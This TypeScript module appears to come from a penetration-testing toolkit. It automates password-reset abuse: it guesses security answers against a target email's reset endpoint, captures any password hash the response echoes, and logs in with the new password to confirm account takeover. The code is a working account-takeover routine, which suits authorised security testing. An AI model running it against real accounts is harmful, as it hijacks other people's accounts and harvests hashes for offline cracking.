import { request, type FetchResult } from "../core/http.js";
import { writeJson, writeArtifact } from "../core/artifacts.js";
import { judge, classifyResponse } from "../core/verdict.js";

/** Password-reset abuse surface: static/weak security answers accepted as
 *  sole credential, reset response echoing password hash (offline-crack
 *  material), and missing notification semantics. Confirmed = reset
 *  succeeded with a dictionary answer AND the new credential authenticates.
 *  "Accepted" and "authenticates" are verdicts (core/verdict): a 2xx login
 *  wall behind the reset endpoint is not an accepted answer, and a 200 whose
 *  body merely mentions "authentication" is not a login. */

export interface ResetInput {
  readonly resetUrl: string;
  readonly loginUrl: string;
  readonly email: string;
  readonly resetTemplate: string;
  readonly loginTemplate: string;
  readonly newPass: string;
  /** answer candidates (bounded) */
  readonly answers: readonly string[];
  readonly outputRoot: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}
export interface ResetResult {
  readonly tried: number;
  readonly acceptedAnswers: string[];
  readonly takeover: boolean;
  readonly hashEcho: string | null;
  readonly evidence: string;
  readonly cases: { answer: string; status: number; bodyPrefix: string }[];
  readonly artifacts: { path: string; bytes: number }[];
}

/** Server-side wording for "that answer is wrong" — the one semantic this
 *  module adds on top of the generic wall screening. */
const REJECTED_ANSWER = /wrong|invalid|incorrect|error|blocked|not match|failed/i;

/** Did the reset endpoint take this answer? Generic walls are judged away
 *  first; then an explicit rejection message in a 2xx body still counts as no. */
const answerAccepted = (r: FetchResult): boolean => {
  if (judge({}, r).kind !== "hit") return false;
  if (classifyResponse(r, { kind: "login" }) === "bad-cred") return false;
  return !REJECTED_ANSWER.test(r.body.slice(0, 300));
};

export const probeResetAbuse = async (input: ResetInput): Promise<ResetResult> => {
  const cases: ResetResult["cases"] = [];
  const accepted: string[] = [];
  let hashEcho: string | null = null;
  for (const a of input.answers.slice(0, 60)) {
    try {
      const body = input.resetTemplate.replaceAll("{EMAIL}", input.email).replaceAll("{ANSWER}", a).replaceAll("{NEWPASS}", input.newPass);
      const r = await request(input.resetUrl, { method: "POST", body, headers: { "content-type": "application/json", ...(input.headers ?? {}) }, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 12000 });
      cases.push({ answer: a, status: r.status, bodyPrefix: r.body.slice(0, 100) });
      if (answerAccepted(r)) {
        accepted.push(a);
        const m = /"password"\s*:\s*"([a-f0-9]{32,128})"/i.exec(r.body);
        if (m && m[1] && !hashEcho) hashEcho = m[1];
        break; // 接受即停(避免多次重置)
      }
    } catch { cases.push({ answer: a, status: 0, bodyPrefix: "" }); }
  }
  // takeover验证: 新密码登录 — a session/token is the proof; a login page is not.
  let takeover = false; let evidence = "reset never accepted";
  if (accepted.length > 0) {
    try {
      const lb = input.loginTemplate.replaceAll("{EMAIL}", input.email).replaceAll("{PASS}", input.newPass);
      const r = await request(input.loginUrl, { method: "POST", body: lb, headers: { "content-type": "application/json", ...(input.headers ?? {}) }, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 12000 });
      const j = judge({}, r);
      takeover = j.kind === "hit" && classifyResponse(r, { kind: "login" }) === "auth-ok";
      evidence = takeover ? `answer "${accepted[0]}" reset accepted; new password authenticates (${r.status}) — full account takeover` : `answer accepted but new password login returned ${r.status}${j.kind === "miss" ? ` (${j.reason})` : " (no session issued)"}`;
    } catch { evidence = `answer "${accepted[0]}" accepted; login verify transport failed`; }
  }
  const artifacts = [
    await writeJson(input.outputRoot, "reset_cases.json", { cases, accepted, takeover, hashEcho }),
    await writeArtifact(input.outputRoot, "reset_abuse.md", ["# Password-reset abuse", "", `- tried ${cases.length} answers, accepted: ${accepted.length}`, `- takeover: **${takeover}**`, `- password-hash echo: ${hashEcho ?? "none"}`, "", evidence].join("\n")),
  ];
  return { tried: cases.length, acceptedAnswers: accepted, takeover, hashEcho, evidence, cases, artifacts };
};
